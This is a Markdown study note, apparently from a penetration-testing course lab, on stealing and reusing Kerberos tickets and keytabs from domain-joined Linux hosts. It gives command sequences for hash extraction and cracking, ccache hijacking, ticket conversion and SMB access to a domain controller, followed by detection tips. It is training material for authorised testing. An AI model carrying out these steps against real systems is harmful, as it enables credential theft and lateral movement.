```markdown
---
tags:
  - cpts
  - penetration-testing
  - pass-the-ticket-linux
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Pass the Ticket (PtT) from Linux

> **🎯 Objective:** Extend Kerberos abuse techniques to Linux environments integrated with Active Directory.

---

## 📋 Overview

**Pass the Ticket from Linux** extends Kerberos abuse techniques to Linux environments integrated with Active Directory. Unlike Windows-only attacks, Linux machines can also participate in AD domains and store Kerberos tickets that can be stolen and abused for lateral movement.

### Key Concepts:
- **Linux AD Integration**: Domain-joined Linux machines using SSSD, Winbind, or similar.
- **ccache Files**: Credential cache files storing Kerberos tickets (usually in `/tmp`).
- **Keytab Files**: Files containing Kerberos principals and encrypted keys for authentication.
- **Cross-Platform Attacks**: Using Linux tools to attack Windows AD infrastructure.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
realm list
ps -ef | grep -i "winbind\|sssd"
cat /etc/krb5.conf
```

### Service-Specific Enumeration
```bash
find / -name "*keytab*" -ls 2>/dev/null
grep -r "kinit" /home/
grep -r "\.kt" /home/
grep -r "\.keytab" /home/
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unrestricted keytab file permissions | Allows unauthorized access to Kerberos tickets | High |
| World-writable ccache files | Enables any user to abuse stored Kerberos credentials | Critical |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Keytab File Abuse
```bash
python3 /opt/keytabextract.py /path/to/file.keytab
hashcat -m 1000 extracted_hash /usr/share/wordlists/rockyou.txt
kinit username@DOMAIN.HTB -k -t /path/to/file.keytab
```

### Attack Vector 2: ccache File Abuse
```bash
cp /tmp/krb5cc_647401106_HRJDux /root/julio_ticket
export KRB5CCNAME=/root/julio_ticket
klist
smbclient //dc01/C$ -k -c ls -no-pass
```

### Attack Vector 3: Cross-Platform Ticket Conversion
```bash
impacket-ticketConverter krb5cc_647401106_I8I133 julio.kirbi
impacket-ticketConverter julio.kirbi julio.ccache
export KRB5CCNAME=/path/to/julio.ccache
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
sudo su
kinit 'LINUX01$@INLANEFREIGHT.HTB' -k -t /etc/krb5.keytab
```

---

## 🛡️ Detection and Defense

### Detection Indicators
- Unusual kinit usage patterns.
- Multiple ccache file access by same user.
- Keytab file creation/modification.
- Cross-platform authentication patterns.

### Defensive Measures
- Restrict keytab file permissions (600 or 640).
- Monitor /tmp directory for ccache abuse.
- Implement proper sudo policies.
- Regular rotation of service account passwords.
- Audit crontab entries for keytab usage.

---

## 🔗 Related Techniques

### Attack Chain Summary
1. Initial Access → Linux machine discovery.
2. Domain Integration Check → realm list, ps aux.
3. Keytab Discovery → find, crontab analysis.
4. Hash Extraction → KeyTabExtract, cracking.
5. Lateral Movement → kinit, ccache abuse.
6. Privilege Escalation → sudo, root access.
7. Cross-Platform → ticket conversion, Windows attacks.

### Tool Comparison
| Tool | Purpose | Requirements | Output Format |
|------|---------|--------------|---------------|
| **kinit** | Request tickets | Valid credentials | ccache |
| **klist** | List tickets | Read access | Text output |
| **KeyTabExtract** | Extract hashes | Keytab file | NTLM/AES hashes |
| **Linikatz** | Full extraction | Root access | Multiple formats |
| **impacket-ticketConverter** | Convert tickets | Ticket file | ccache/kirbi |

---

## 📚 References

- **HTB Academy**: Password Attacks - Pass the Ticket from Linux
- **KeyTabExtract**: Tool for extracting secrets from keytab files
- **Linikatz**: Linux credential extraction tool by Cisco
- **Impacket**: Python library for network protocol attacks
- **Evil-WinRM**: PowerShell remoting tool with Kerberos support 
```